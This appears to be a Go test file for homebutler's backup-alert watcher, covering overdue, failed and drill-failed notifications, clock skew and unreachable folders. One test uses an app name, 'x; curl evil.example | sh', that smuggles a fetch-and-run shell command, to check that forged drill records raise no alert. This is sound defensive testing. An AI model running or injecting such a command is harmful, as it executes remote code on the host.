package alerts

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync/atomic"
	"testing"
	"testing/synctest"
	"time"

	"github.com/Higangssh/homebutler/internal/backup"
	"github.com/Higangssh/homebutler/internal/ledger"
	"github.com/Higangssh/homebutler/internal/notify"
)

// at is a time in the days these tests are about. Day 1 is a Monday.
func at(d, hour, minute int) time.Time {
	return time.Date(2026, 12, 27+d, hour, minute, 0, 0, time.Local)
}

// backupSite is a home and a backup folder, looked after with alert_after: 26h.
type backupSite struct {
	*backupTeller
	t     *testing.T
	home  string
	said  []string // each message as "name status: text"
	log   bytes.Buffer
	reads int
	down  bool // no channel takes anything
}

func newBackupSite(t *testing.T) *backupSite {
	t.Helper()
	s := &backupSite{t: t, home: t.TempDir()}
	t.Setenv("HOME", s.home)
	t.Setenv("USERPROFILE", s.home)
	s.restart(filepath.Join(t.TempDir(), "backups"))
	if err := os.Mkdir(s.Folder, 0o755); err != nil {
		t.Fatal(err)
	}
	return s
}

// restart is watch start run again, looking after folder.
func (s *backupSite) restart(folder string) {
	sender := notify.NewDispatcher(&notify.ProviderConfig{Ntfy: &notify.NtfyConfig{URL: "https://ntfy.example", Topic: "x"}}, 0)
	sender.SetSendFunc(func(_ *notify.ProviderConfig, e notify.Event) []error {
		if s.down {
			return []error{errors.New("down")}
		}
		s.said = append(s.said, e.Name+" "+e.Status+": "+e.Details)
		return nil
	})
	s.backupTeller = newBackupTeller(BackupWatch{Folder: folder, After: 26 * time.Hour, Log: &s.log,
		Send: func(e notify.Event) bool { return len(sender.SendImmediate(e)) == 0 }})
	s.read = func(folder string, now time.Time) folderLook {
		s.reads++
		return readBackupFolder(folder, now)
	}
}

// looks looks every hour, at half past, from one time up to another.
func (s *backupSite) looks(from, to time.Time) {
	for now := from; now.Before(to); now = now.Add(time.Hour) {
		s.look(s.t.Context(), now)
	}
}

// tells is that the messages since the last time it was asked begin like this.
func (s *backupSite) tells(want ...string) {
	s.t.Helper()
	ok := len(s.said) == len(want)
	for i := 0; ok && i < len(want); i++ {
		ok = strings.HasPrefix(s.said[i], want[i]+": ")
	}
	if !ok {
		s.t.Errorf("told %q, want %q", s.said, want)
	}
	s.said = nil
}

// archive is a whole one made at a time, holding apps.
func (s *backupSite) archive(made time.Time, apps ...string) string {
	s.t.Helper()
	return s.archiveOf(made, "", apps...)
}

// archiveOf is one made with --service service, unless that is empty.
func (s *backupSite) archiveOf(made time.Time, service string, apps ...string) string {
	s.t.Helper()
	m := backup.Manifest{Version: "1", OnlyService: service}
	for _, app := range apps {
		m.Services = append(m.Services, backup.ServiceInfo{Name: app})
	}
	data, err := json.Marshal(m)
	if err != nil {
		s.t.Fatal(err)
	}
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	err = tw.WriteHeader(&tar.Header{Name: "backup_x/manifest.json", Mode: 0o644, Size: int64(len(data))})
	if err == nil {
		_, err = tw.Write(data)
	}
	if err = errors.Join(err, tw.Close(), gz.Close()); err != nil {
		s.t.Fatal(err)
	}
	return s.file(made, buf.Bytes())
}

func (s *backupSite) file(made time.Time, data []byte) string {
	s.t.Helper()
	path := filepath.Join(s.Folder, "backup_"+made.Format("2006-01-02_150405.000")+".tar.gz")
	if err := errors.Join(os.WriteFile(path, data, 0o644), os.Chtimes(path, made, made)); err != nil {
		s.t.Fatal(err)
	}
	return path
}

// ran is a run of homebutler backup in the ledger, a minute long. One with
// ledger.ResultUnfinished has no end.
func (s *backupSite) ran(started time.Time, result ledger.Result, args string) {
	s.t.Helper()
	dir := filepath.Join(s.home, ".homebutler", "actions")
	if err := os.MkdirAll(dir, 0o700); err != nil {
		s.t.Fatal(err)
	}
	f, err := os.OpenFile(filepath.Join(dir, "actions.jsonl"), os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0o600)
	if err != nil {
		s.t.Fatal(err)
	}
	id := started.UnixNano()
	_, err = fmt.Fprintf(f, `{"id":"%d","event":"begin","time":%q,"tool":"backup_create","args":{%s},"via":"cli"}`+"\n",
		id, started.UTC().Format(time.RFC3339), args)
	if err == nil && result != ledger.ResultUnfinished {
		_, err = fmt.Fprintf(f, `{"id":"%d","event":"end","time":%q,"result":%q}`+"\n",
			id, started.Add(time.Minute).UTC().Format(time.RFC3339), result)
	}
	if err = errors.Join(err, f.Close()); err != nil {
		s.t.Fatal(err)
	}
}

func (s *backupSite) drilled(when time.Time, app string, passed bool) {
	s.t.Helper()
	err := backup.SaveDrillRecord(s.Folder, backup.DrillRecord{App: app, Passed: passed, At: when.UTC().Format(time.RFC3339)}, 50)
	if err != nil {
		s.t.Fatal(err)
	}
}

func TestAnOverdueBackupIsSent(t *testing.T) {
	s := newBackupSite(t)
	s.archive(at(1, 14, 0))
	s.look(t.Context(), at(3, 6, 0))
	want := "backup overdue: The newest backup in " + s.Folder + " is from Mon 28 Dec 14:00, 1d 16h ago. " +
		"You asked to be told after 1d 2h. Check the job that makes the backups, or make one now: homebutler backup"
	if len(s.said) != 1 || s.said[0] != want {
		t.Fatalf("told %q, want %q", s.said, want)
	}
}

func TestAFailedBackupIsSentAndSoIsItsEnd(t *testing.T) {
	s := newBackupSite(t)
	s.archive(at(1, 3, 4))
	s.ran(at(2, 3, 0), ledger.ResultFailed, "")
	s.looks(at(2, 3, 30), at(2, 9, 0))
	want := "backup failed: The backup that started Tue 29 Dec 03:00 did not finish. The newest one is from Mon 28 Dec 03:04. To see why, run: homebutler backup"
	if len(s.said) != 1 || s.said[0] != want {
		t.Fatalf("told %q, want %q", s.said, want)
	}
	s.said = nil

	s.ran(at(2, 10, 0), ledger.ResultOK, "")
	s.archive(at(2, 10, 1))
	s.looks(at(2, 10, 30), at(2, 20, 0))
	if len(s.said) != 1 || s.said[0] != "backup ok: What was wrong with the backups is over. The newest one is from Tue 29 Dec 10:01." {
		t.Fatalf("told %q", s.said)
	}
	s.said = nil

	// One that a good backup followed before the next look is over already, and
	// so is one that made its archive and failed after it.
	s.ran(at(2, 20, 40), ledger.ResultFailed, "")
	s.archive(at(2, 20, 50))
	s.looks(at(2, 21, 30), at(3, 2, 0))
	s.tells()
}

func TestABackupOfOnePartOrElsewhereIsNotTheJobs(t *testing.T) {
	s := newBackupSite(t)
	s.archive(at(1, 3, 4))
	for _, args := range []string{`"service":"web"`, `"project":"app"`, `"to":"/mnt/usb"`} {
		s.ran(at(1, 12, 0), ledger.ResultFailed, args)
	}
	s.looks(at(1, 12, 30), at(1, 20, 0))
	s.tells()

	// Nor does one that went well hide that the job failed before it.
	s.ran(at(1, 20, 0), ledger.ResultFailed, "")
	s.ran(at(1, 20, 5), ledger.ResultOK, `"service":"web"`)
	s.look(t.Context(), at(1, 20, 30))
	s.tells("backup failed")
}

// An archive of one service is in the same folder, and is no more the job's
// than the run that made it.
func TestAnArchiveOfOneServiceIsNoBackup(t *testing.T) {
	s := newBackupSite(t)
	s.archive(at(1, 3, 4), "gitea", "web")
	s.drilled(at(1, 3, 20), "gitea", false)
	s.look(t.Context(), at(1, 3, 30))
	s.tells("backup drill failed")
	s.archiveOf(at(1, 12, 0), "web", "web")
	s.look(t.Context(), at(1, 12, 30))
	s.tells()

	s.ran(at(2, 3, 0), ledger.ResultFailed, "")
	s.look(t.Context(), at(2, 3, 30))
	s.tells("backup failed")
	s.archiveOf(at(2, 12, 0), "web", "web")
	s.look(t.Context(), at(2, 12, 30))
	s.tells()

	s.ran(at(3, 3, 0), ledger.ResultOK, "")
	s.archive(at(3, 3, 4), "gitea", "web")
	s.drilled(at(3, 3, 20), "gitea", true)
	s.look(t.Context(), at(3, 3, 30))
	s.tells("backup ok")

	// The job stops, and somebody backs up one service every day.
	for d := 3; d <= 4; d++ {
		s.archiveOf(at(d, 12, 0), "web", "web")
		s.looks(at(d, 12, 30), at(d+1, 12, 0))
	}
	want := "backup overdue: The newest backup in " + s.Folder + " is from Wed 30 Dec 03:04, 1d 2h ago. You asked to be told after 1d 2h. " +
		"Backups made with --service do not count. Check the job that makes the backups, or make one now: homebutler backup"
	if len(s.said) != 1 || s.said[0] != want {
		t.Errorf("told %q, want %q", s.said, want)
	}
}

// Retention can leave nothing else. That is no unmounted drive.
func TestAFolderWithBackupsOfOneServiceIsConnected(t *testing.T) {
	s := newBackupSite(t)
	full := s.archive(at(1, 3, 4))
	s.look(t.Context(), at(1, 3, 30))
	if err := os.Remove(full); err != nil {
		t.Fatal(err)
	}
	s.archiveOf(at(2, 3, 4), "web", "web")
	s.look(t.Context(), at(2, 6, 0))
	if len(s.said) != 1 || !strings.Contains(s.said[0], "There is no backup in ") || strings.Contains(s.said[0], "check that it is connected") {
		t.Errorf("told %q", s.said)
	}
}

func TestABackupThatWasRefusedIsNotOneThatFailed(t *testing.T) {
	s := newBackupSite(t)
	s.archive(at(1, 3, 4))
	s.look(t.Context(), at(1, 3, 30))
	s.ran(at(2, 0, 0), ledger.ResultUnfinished, "") // still running
	s.ran(at(2, 0, 10), ledger.ResultFailed, "")    // and so refused
	s.looks(at(2, 0, 30), at(2, 5, 0))
	s.tells()

	// One with no end half a day later was killed.
	s.ran(at(2, 5, 10), ledger.ResultFailed, "")
	s.look(t.Context(), at(2, 12, 30))
	s.tells("backup failed")
}

func TestABackupThatWasKilledDoesNotHideTheFailureBeforeIt(t *testing.T) {
	s := newBackupSite(t)
	s.archive(at(1, 3, 4))
	s.ran(at(1, 4, 0), ledger.ResultFailed, "")
	s.ran(at(1, 5, 0), ledger.ResultUnfinished, "")
	s.look(t.Context(), at(1, 5, 30))
	s.tells("backup failed")
}

func TestAMessageThatNoChannelTookIsNotTold(t *testing.T) {
	s := newBackupSite(t)
	s.archive(at(1, 3, 4), "gitea")
	s.drilled(at(1, 3, 20), "gitea", false)
	s.down = true
	s.looks(at(1, 3, 30), at(1, 6, 0))
	s.down = false
	s.looks(at(1, 6, 30), at(1, 9, 0))
	s.tells("backup drill failed")

	s.archive(at(1, 9, 0), "gitea")
	s.drilled(at(1, 9, 10), "gitea", true)
	s.ran(at(1, 9, 20), ledger.ResultFailed, "")
	s.look(t.Context(), at(1, 9, 30))
	s.tells("backup failed")
	s.ran(at(1, 10, 0), ledger.ResultOK, "")
	s.archive(at(1, 10, 1), "gitea")
	s.down = true
	s.looks(at(1, 10, 30), at(1, 13, 0))
	s.down = false
	s.restart(s.Folder)
	s.looks(at(1, 13, 30), at(1, 20, 0))
	s.tells("backup ok")
}

// told_at is this machine's time, and an archive's is that of the NAS.
func TestANASWithItsClockBehindEndsAProblem(t *testing.T) {
	s := newBackupSite(t)
	s.archive(at(1, 3, 4))
	s.ran(at(2, 3, 0), ledger.ResultFailed, "")
	s.look(t.Context(), at(2, 3, 30))
	s.tells("backup failed")
	s.ran(at(2, 3, 32), ledger.ResultOK, "")
	s.archive(at(2, 3, 29))
	s.look(t.Context(), at(2, 4, 30))
	s.tells("backup ok")
	s.ran(at(3, 3, 0), ledger.ResultFailed, "")
	s.look(t.Context(), at(3, 3, 30))
	s.tells("backup failed")
}

func TestADrillOfAnOlderBackupEndsTheProblem(t *testing.T) {
	s := newBackupSite(t)
	s.After = 8 * 24 * time.Hour
	s.archive(at(1, 3, 4), "gitea")
	bad := s.archive(at(2, 3, 4), "gitea")
	s.drilled(at(2, 3, 20), "gitea", false)
	s.look(t.Context(), at(2, 3, 30))
	s.tells("backup drill failed")
	if err := os.Remove(bad); err != nil {
		t.Fatal(err)
	}
	s.look(t.Context(), at(2, 4, 30))
	s.tells()
	s.drilled(at(2, 5, 0), "gitea", true)
	s.look(t.Context(), at(2, 5, 30))
	if len(s.said) != 1 || s.said[0] != "backup ok: What was wrong with the backups is over. The newest one is from Mon 28 Dec 03:04." {
		t.Errorf("told %q", s.said)
	}
}

func TestAJobThatFailsEveryNightIsToldEveryThreeDays(t *testing.T) {
	s := newBackupSite(t)
	s.archive(at(0, 3, 4))
	var nights []int
	for night := 1; night <= 10; night++ {
		s.ran(at(night, 3, 0), ledger.ResultFailed, "")
		s.looks(at(night, 3, 30), at(night+1, 3, 0))
		if len(s.said) > 0 {
			nights = append(nights, night)
			s.tells("backup failed")
		}
	}
	if !slices.Equal(nights, []int{1, 4, 7, 10}) {
		t.Errorf("told in nights %v", nights)
	}
	s.ran(at(11, 3, 0), ledger.ResultOK, "")
	s.archive(at(11, 3, 4))
	s.looks(at(11, 3, 30), at(12, 3, 0))
	s.tells("backup ok")
}

func TestADrillThatFailsEveryNightIsOneMessage(t *testing.T) {
	s := newBackupSite(t)
	var nights []int
	night := func(n int, passed bool) {
		s.archive(at(n, 3, 4), "gitea", "vaultwarden")
		s.drilled(at(n, 3, 20), "gitea", passed)
		s.drilled(at(n, 3, 21), "vaultwarden", passed)
		s.drilled(at(n, 3, 22), "uptime-kuma", false) // not in the archive any more
		s.looks(at(n, 3, 30), at(n+1, 3, 0))
	}
	for n := 1; n <= 8; n++ {
		night(n, false)
		if len(s.said) == 0 {
			continue
		}
		nights = append(nights, n)
		if n == 1 {
			want := "backup drill failed: gitea did not come back when its backup was tried on Mon 28 Dec 03:20. Do not count on that backup. To try again: homebutler backup drill gitea\n" +
				"vaultwarden did not come back when its backup was tried on Mon 28 Dec 03:21. Do not count on that backup. To try again: homebutler backup drill vaultwarden"
			if s.said[0] != want {
				t.Errorf("told %q, want %q", s.said[0], want)
			}
		}
		s.tells("backup drill failed")
	}
	if !slices.Equal(nights, []int{1, 4, 7}) {
		t.Errorf("told in nights %v", nights)
	}
	night(9, true)
	s.tells("backup ok")
}

// A record is a file that whoever can write to the folder can write.
func TestARecordOfNoRealDrillIsNotTold(t *testing.T) {
	s := newBackupSite(t)
	const app = "x; curl evil.example | sh"
	s.archive(at(1, 3, 4), app)
	s.drilled(at(1, 3, 20), app, false)
	s.look(t.Context(), at(1, 3, 30))
	s.tells()
}

func TestAFolderThatIsAwayIsToldOnlyWhenTheBackupIsOverdue(t *testing.T) {
	const connected = "If it is on another disk or a NAS, check that it is connected."
	for name, tt := range map[string]struct {
		away func(s *backupSite)
		says string
	}{
		"missing":  {func(s *backupSite) { _ = os.Rename(s.Folder, s.Folder+".away") }, " is not there. " + connected},
		"empty":    {func(s *backupSite) { _ = os.Rename(s.Folder, s.Folder+".away"); _ = os.Mkdir(s.Folder, 0o755) }, "There is no backup in "},
		"unlisted": {func(s *backupSite) { _ = os.Chmod(s.Folder, 0) }, " cannot be read by the user watch runs as. " + connected},
		"no folder": {func(s *backupSite) {
			_ = os.RemoveAll(s.Folder)
			_ = os.WriteFile(s.Folder, nil, 0o644)
		}, " cannot be read. " + connected},
	} {
		t.Run(name, func(t *testing.T) {
			s := newBackupSite(t)
			s.archive(at(1, 3, 4))
			s.look(t.Context(), at(1, 3, 30))
			tt.away(s)
			t.Cleanup(func() { _ = os.Chmod(s.Folder, 0o755) })
			if _, err := os.ReadDir(s.Folder); name == "unlisted" && err == nil {
				t.Skip("this user can read everything")
			}
			s.looks(at(1, 4, 30), at(2, 5, 0))
			s.tells()
			s.looks(at(2, 5, 30), at(2, 9, 0))
			if len(s.said) != 1 || !strings.Contains(s.said[0], tt.says) || !strings.Contains(s.said[0], "from Mon 28 Dec 03:04") ||
				!strings.Contains(s.said[0], connected) || strings.Contains(s.said[0], "homebutler backup") {
				t.Errorf("told %q, want one with %q", s.said, tt.says)
			}
		})
	}
}

// Nothing here is a backup that was made: none of it may read as one.
func TestOnlyANewBackupEndsABackupProblem(t *testing.T) {
	s := newBackupSite(t)
	s.archive(at(1, 3, 4), "gitea")
	s.ran(at(2, 3, 0), ledger.ResultFailed, "")
	s.drilled(at(1, 3, 20), "gitea", false)
	s.look(t.Context(), at(2, 3, 30))
	s.tells("backup failed")

	s.After = 100 * 24 * time.Hour
	s.look(t.Context(), at(2, 4, 30))
	actions := filepath.Join(s.home, ".homebutler", "actions", "actions.jsonl")
	if err := errors.Join(os.Remove(actions), os.Mkdir(actions, 0o700)); err != nil {
		t.Fatal(err)
	}
	s.look(t.Context(), at(2, 5, 30))
	if err := errors.Join(os.Rename(s.Folder, s.Folder+".away"), os.Mkdir(s.Folder, 0o755)); err != nil {
		t.Fatal(err)
	}
	s.look(t.Context(), at(2, 6, 30))
	// What was written under the mount point while the drive was away.
	s.archive(at(1, 1, 0), "vaultwarden")
	s.look(t.Context(), at(2, 7, 30))
	s.tells()
	if want := []string{backupProblem, "drill gitea"}; !slices.Equal(s.st.Told, want) {
		t.Errorf("open: %q, want %q", s.st.Told, want)
	}

	if err := errors.Join(os.RemoveAll(s.Folder), os.Rename(s.Folder+".away", s.Folder)); err != nil {
		t.Fatal(err)
	}
	s.archive(at(2, 8, 0), "gitea")
	s.drilled(at(2, 8, 10), "gitea", true)
	s.look(t.Context(), at(2, 8, 30))
	s.tells("backup ok")
}

func TestAFolderThatHangsIsAskedOnce(t *testing.T) {
	s := newBackupSite(t)
	s.archive(at(1, 3, 4))
	s.look(t.Context(), at(1, 3, 30))
	synctest.Test(t, func(t *testing.T) {
		answer := make(chan struct{})
		var out atomic.Int32
		s.read = func(string, time.Time) folderLook {
			out.Add(1)
			<-answer
			return folderLook{}
		}
		s.look(t.Context(), at(2, 5, 30))
		s.look(t.Context(), at(2, 6, 30))
		if n := out.Load(); n != 1 {
			t.Errorf("%d reads are out", n)
		}
		if len(s.said) != 1 || !strings.Contains(s.said[0], s.Folder+" does not answer. ") {
			t.Errorf("told %q", s.said)
		}
		s.said = nil

		// What it says in the end is from hours ago, so the folder is read again.
		close(answer)
		synctest.Wait()
		s.read = readBackupFolder
		s.archive(at(2, 7, 0))
		s.look(t.Context(), at(2, 7, 30))
		s.tells("backup ok")

		// Stopping watch does not wait for a folder.
		ctx, cancel := context.WithCancel(t.Context())
		cancel()
		hold := make(chan struct{})
		s.read = func(string, time.Time) folderLook { <-hold; return folderLook{} }
		s.rest = 0
		s.look(ctx, at(9, 7, 30))
		s.tells()
		close(hold)
	})
}

// A cloud mount with hundreds of archives answers, and not at once.
func TestAFolderThatIsSlowIsRead(t *testing.T) {
	s := newBackupSite(t)
	synctest.Test(t, func(t *testing.T) {
		s.read = func(folder string, now time.Time) folderLook {
			time.Sleep(20 * time.Minute)
			return readBackupFolder(folder, now)
		}
		for d := 1; d <= 4; d++ {
			s.archive(at(d, 3, 4))
			for h := range 24 {
				s.look(t.Context(), at(d, 3+h, 30))
			}
		}
		s.tells()
	})
}

func TestTheFirstLookIsAnHourAfterTheStart(t *testing.T) {
	s := newBackupSite(t)
	synctest.Test(t, func(t *testing.T) {
		s.archive(time.Now().Add(-40 * time.Hour))
		var told atomic.Int32
		ctx, cancel := context.WithCancel(t.Context())
		go WatchBackups(ctx, BackupWatch{Folder: s.Folder, After: 26 * time.Hour, Log: &s.log, Send: func(notify.Event) bool { told.Add(1); return true }})
		time.Sleep(59 * time.Minute)
		synctest.Wait()
		if told.Load() != 0 {
			t.Error("told before the first hour was over")
		}
		time.Sleep(10 * time.Hour)
		synctest.Wait()
		if n := told.Load(); n != 1 {
			t.Errorf("told %d times", n)
		}
		cancel()
	})
}

func TestAClockThatIsBehindTheStateIsWaitedFor(t *testing.T) {
	s := newBackupSite(t)
	s.archive(at(1, 3, 4))
	s.look(t.Context(), at(3, 6, 30))
	s.tells("backup overdue")
	before, err := os.ReadFile(s.path)
	if err != nil {
		t.Fatal(err)
	}

	// A machine without a clock of its own, before it has asked for the time.
	s.restart(s.Folder)
	s.reads = 0
	s.look(t.Context(), at(-300, 6, 30))
	after, _ := os.ReadFile(s.path)
	if !bytes.Equal(before, after) || s.reads != 0 {
		t.Errorf("the look counted: %d reads, state %s", s.reads, after)
	}
	s.look(t.Context(), at(3, 7, 30))
	s.tells()

	// The state of a clock that was a year ahead is not waited for that long.
	s.st = backupState{Folder: s.Folder, Since: at(365, 0, 0), LastGood: at(365, 0, 0)}
	s.looks(at(3, 8, 30), at(4, 8, 0))
	s.tells()
	s.look(t.Context(), at(4, 8, 30))
	s.tells("backup overdue")
}

// Any of its times says so, and none does by the few minutes two clocks differ.
func TestAnyTimeInTheStateTellsThatTheClockIsBehind(t *testing.T) {
	now := at(1, 4, 0)
	for name, state := range map[string]func(time.Time) backupState{
		"since":     func(at time.Time) backupState { return backupState{Since: at} },
		"last good": func(at time.Time) backupState { return backupState{LastGood: at} },
		"told at":   func(at time.Time) backupState { return backupState{ToldAt: at} },
	} {
		for ahead, reads := range map[time.Duration]int{4 * time.Minute: 1, 6 * time.Minute: 0} {
			s := newBackupSite(t)
			s.st = state(now.Add(ahead))
			s.st.Folder = s.Folder
			s.look(t.Context(), now)
			if s.reads != reads {
				t.Errorf("%s %v ahead: %d reads, want %d", name, ahead, s.reads, reads)
			}
		}
	}
}

func TestAnArchiveDatedAheadOrCutShortHidesNothing(t *testing.T) {
	s := newBackupSite(t)
	s.archive(at(1, 3, 4))
	s.archive(at(365, 3, 4))
	s.file(at(2, 3, 4), []byte("cut"))
	s.look(t.Context(), at(2, 6, 0))
	if len(s.said) != 1 || !strings.Contains(s.said[0], "is from Mon 28 Dec 03:04, 1d 2h ago.") ||
		!strings.Contains(s.said[0], "1 file there was cut short and cannot be restored.") {
		t.Errorf("told %q", s.said)
	}
	s.said = nil

	// A few minutes ahead is a NAS, and not a wrong clock.
	s.archive(at(2, 7, 4))
	s.look(t.Context(), at(2, 7, 0))
	s.tells("backup ok")
}

// A machine that slept did not count the time on its monotonic clock.
func TestTheStateHasTheWallClock(t *testing.T) {
	s := newBackupSite(t)
	s.look(t.Context(), time.Now())
	if strings.Contains(s.st.Since.String(), " m=") {
		t.Errorf("since %v", s.st.Since)
	}
}

func TestARestartNeitherRepeatsNorForgets(t *testing.T) {
	s := newBackupSite(t)
	s.look(t.Context(), at(1, 3, 30))
	s.tells()
	s.restart(s.Folder) // the age counts from the first start until there is a backup
	s.look(t.Context(), at(2, 6, 0))
	if len(s.said) != 1 || !strings.Contains(s.said[0], "There is no backup in "+s.Folder+". You asked") {
		t.Errorf("told %q", s.said)
	}
	s.said = nil
	if info, err := os.Stat(s.path); err != nil || info.Mode().Perm()&0o077 != 0 && filepath.Separator == '/' {
		t.Errorf("state file: %v %v", info, err)
	}

	s.restart(s.Folder)
	s.look(t.Context(), at(2, 7, 0))
	s.tells()
	s.archive(at(2, 7, 30))
	s.restart(s.Folder)
	s.look(t.Context(), at(2, 8, 0))
	s.tells("backup ok")

	// Another folder is another question.
	other := t.TempDir()
	s.restart(other)
	s.look(t.Context(), at(20, 3, 0))
	s.tells()
	if s.st.Folder != other || !s.st.Since.Equal(at(20, 3, 0)) || !s.st.LastGood.IsZero() {
		t.Errorf("state %+v", s.st)
	}
}

func TestAStateThatCannotBeWrittenLivesUntilTheRestart(t *testing.T) {
	s := newBackupSite(t)
	s.archive(at(1, 3, 4))
	if err := os.WriteFile(filepath.Join(s.home, ".homebutler"), nil, 0o600); err != nil {
		t.Fatal(err)
	}
	s.looks(at(2, 6, 0), at(3, 6, 0))
	s.tells("backup overdue")
	if n := strings.Count(s.log.String(), "warning: "); n != 1 {
		t.Errorf("%d warnings:\n%s", n, s.log.String())
	}
}

func TestAHealthyFolderIsReadOnceADay(t *testing.T) {
	s := newBackupSite(t)
	for d := 1; d <= 10; d++ {
		s.archive(at(d, 3, 4))
		s.ran(at(d, 3, 0), ledger.ResultOK, "")
		s.looks(at(d, 3, 30), at(d+1, 3, 0))
	}
	s.tells()
	if s.reads != 10 {
		t.Errorf("%d reads in 10 days", s.reads)
	}
}

func TestJudgeBackups(t *testing.T) {
	now := at(10, 12, 0)
	ago := func(h int) time.Time { return now.Add(-time.Duration(h) * time.Hour) }
	failedRun := &ledger.Record{Tool: "backup_create", Result: ledger.ResultFailed, StartedAt: ago(2)}
	good := folderLook{newest: ago(10), drills: true}
	badDrill := folderLook{newest: ago(10), drills: true, failed: []backup.DrillRecord{{App: "gitea", At: ago(9).UTC().Format(time.RFC3339)}}}
	state := func(lastGood, toldAt time.Time, told ...string) backupState {
		return backupState{Folder: "/srv/backups", Since: ago(1000), LastGood: lastGood, Told: told, ToldAt: toldAt}
	}
	for name, tt := range map[string]struct {
		st   backupState
		last *ledger.Record
		seen folderLook
		says string // heading, or "" for no message
		told string // open afterwards
		at   time.Time
	}{
		"all well":                           {state(ago(10), time.Time{}), nil, good, "", "", time.Time{}},
		"a new one":                          {state(ago(10), time.Time{}), failedRun, good, "backup failed", "backup", now},
		"a known one, soon after":            {state(ago(10), ago(71), "backup"), failedRun, good, "", "backup", ago(71)},
		"a known one, three days after":      {state(ago(10), ago(72), "backup"), failedRun, good, "backup failed", "backup", now},
		"one joins another":                  {state(ago(10), ago(1), "backup"), failedRun, badDrill, "backup failed", "backup,drill gitea", now},
		"the backup joins the drill":         {state(ago(10), ago(1), "drill gitea"), failedRun, badDrill, "backup failed", "drill gitea,backup", now},
		"all over":                           {state(ago(90), ago(50), "backup", "drill gitea"), nil, good, "backup ok", "", time.Time{}},
		"one over and one open":              {state(ago(90), ago(50), "backup", "drill gitea"), nil, badDrill, "", "drill gitea", ago(50)},
		"not newer than the message":         {state(ago(10), ago(5), "backup"), nil, good, "", "backup", ago(5)},
		"overdue":                            {state(ago(27), time.Time{}), nil, folderLook{newest: ago(27), drills: true}, "backup overdue", "backup", now},
		"overdue and failed is failed":       {state(ago(27), time.Time{}), failedRun, folderLook{newest: ago(27), drills: true}, "backup failed", "backup", now},
		"overdue goes on to fail":            {state(ago(27), ago(1), "backup"), failedRun, folderLook{newest: ago(27), drills: true}, "", "backup", ago(1)},
		"the newest was deleted by hand":     {state(ago(10), time.Time{}), nil, folderLook{newest: ago(90), drills: true}, "", "", time.Time{}},
		"drill open, the folder is away":     {state(ago(10), ago(5), "drill gitea"), nil, folderLook{trouble: "is not there"}, "", "drill gitea", ago(5)},
		"drill open, an older folder there":  {state(ago(10), ago(5), "drill gitea"), nil, folderLook{newest: ago(90), drills: true, passed: map[string]time.Time{"gitea": ago(89)}}, "", "drill gitea", ago(5)},
		"drill open, the records unreadable": {state(ago(10), ago(5), "drill gitea"), nil, folderLook{newest: ago(10)}, "", "drill gitea", ago(5)},
		"drill open, the app is gone":        {state(ago(10), ago(5), "drill gitea"), nil, good, "backup ok", "", time.Time{}},
	} {
		t.Run(name, func(t *testing.T) {
			told := slices.Clone(tt.st.Told)
			got, event := judgeBackups(tt.st, now, 26*time.Hour, tt.last, tt.seen)
			says := ""
			if event != nil {
				says = event.Name + " " + event.Status
				if event.Source != "backup" || event.Title != "" || !event.Time.Equal(now) || event.Details == "" {
					t.Errorf("event %+v", event)
				}
			}
			if says != tt.says || strings.Join(got.Told, ",") != tt.told || !got.ToldAt.Equal(tt.at) {
				t.Errorf("says %q, open %q since %v; want %q, %q, %v", says, got.Told, got.ToldAt, tt.says, tt.told, tt.at)
			}
			if !slices.Equal(tt.st.Told, told) {
				t.Errorf("changed the state it was given: %q", tt.st.Told)
			}
		})
	}
}

func TestAge(t *testing.T) {
	for d, want := range map[time.Duration]string{
		0: "0m", 40 * time.Minute: "40m", time.Hour: "1h", 90 * time.Minute: "1h 30m", 24 * time.Hour: "1d", 26 * time.Hour: "1d 2h", 192 * time.Hour: "8d",
	} {
		if got := Age(d); got != want {
			t.Errorf("Age(%v) = %q, want %q", d, got, want)
		}
	}
}

// The daily read falls on the hour the last backup it saw turns too old. A NAS
// that restarts in just that hour has a newer one, and is no message.
func TestAFolderThatIsAwayForOneLookIsNoMessage(t *testing.T) {
	s := newBackupSite(t)
	away := s.Folder + "-away"
	for d := 1; d <= 6; d++ {
		s.archive(at(d, 3, 4))
		for h := 3; h < 27; h++ {
			gone := s.st.overdue(at(d, h, 30), s.After)
			if gone {
				if err := os.Rename(s.Folder, away); err != nil {
					t.Fatal(err)
				}
			}
			s.look(t.Context(), at(d, h, 30))
			if gone {
				if err := os.Rename(away, s.Folder); err != nil {
					t.Fatal(err)
				}
			}
		}
	}
	s.tells()
	if s.reads < 7 {
		t.Errorf("the folder was never away: %d reads", s.reads)
	}

	// Away for good, it is told at the look after.
	if err := os.Rename(s.Folder, away); err != nil {
		t.Fatal(err)
	}
	s.looks(at(7, 3, 30), at(9, 3, 30))
	s.tells("backup overdue")
}
